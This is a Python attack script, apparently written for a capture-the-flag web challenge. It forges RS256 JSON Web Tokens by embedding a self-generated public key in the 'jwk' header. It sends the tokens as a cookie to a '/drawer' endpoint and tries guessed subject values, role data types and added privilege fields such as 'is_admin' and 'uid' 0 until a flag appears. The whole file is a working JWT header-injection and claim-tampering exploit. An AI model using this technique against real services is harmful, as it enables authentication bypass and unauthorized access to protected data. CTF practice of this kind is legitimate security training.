#!/usr/bin/env python3
"""Brute common sub values + check if any other field matters."""
import base64, json, subprocess, sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-d6fc0e93998cc49e.tjc.tf'

def make(payload):
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

def test(payload, label):
    token = make(payload)
    r = subprocess.run(['curl','-sL','-m','8','-w','\n%{http_code}', f'{URL}/drawer','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    body, _, code = r.stdout.rpartition('\n')
    if 'tjctf{' in body: print(f'[{label}] *** FLAG ***\n{body[:2000]}'); return True
    s = 'REJ' if 'rejected' in body else 'ROLE' if 'stays shut' in body else 'NOBADGE' if 'badge is required' in body else f'NEW({body[:400]})'
    if s.startswith('NEW'):
        print(f'[{label}] code={code} {s[:500]}')
    return False

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"X",
        "role":"visitor","iat":1779007434,"nbf":1779007434,"exp":1799999999}

# Test special sub values
subs = ['0000000000000000','ffffffffffffffff','1234567890abcdef','deadbeefdeadbeef',
        '0000000000000001','aaaaaaaaaaaaaaaa','baadf00dbaadf00d','c0ffeeec0ffeeec0',
        'admin','administrator','vault','vault-keeper','below','ledger','flag',
        'cafebabecafebabe','12345678','1','0','admin1','admin2','admin0',
        # Maybe sub is HASH of something
        '21232f297a57a5a7',  # md5('admin')[:16]
        'd033e22ae348aeb5',  # sha1('admin')[:16]
        # Standard CTF guesses
        'AAAAAAAAAAAAAAAA','aaaaaaaaaaaaaaaa','BBBBBBBBBBBBBBBB',
        '7e5ee98f5826dc1d',  # arbitrary
        '00000000-0000-0000-0000-000000000000',
        ]
print(f'Testing {len(subs)} sub values...')
for sub in subs:
    p = dict(base); p['sub'] = sub
    if test(p, f'sub={sub}'): sys.exit(0)

# Test 'role' as different data types
print('\nTesting role types...')
for r in [True, 1, 0, None, ['admin'], {'name':'admin'}]:
    p = dict(base); p['role'] = r
    if test(p, f'role={r!r}'): sys.exit(0)

# Test extra/missing fields
print('\nExtra fields...')
for extra in [{'admin':True}, {'is_admin':True}, {'can_access_vault':True},
              {'permissions':['vault']}, {'scope':'vault'}, {'level':99},
              {'access':'all'}, {'features':['vault']}, {'authorized_paths':['/drawer']},
              {'flags':['admin']}, {'rights':'vault'}, {'priv':'admin'},
              {'_id':'admin'}, {'user_id':1}, {'uid':0}]:
    p = dict(base); p['role']='visitor'; p.update(extra)
    if test(p, f'+{extra}'): sys.exit(0)
print('done')
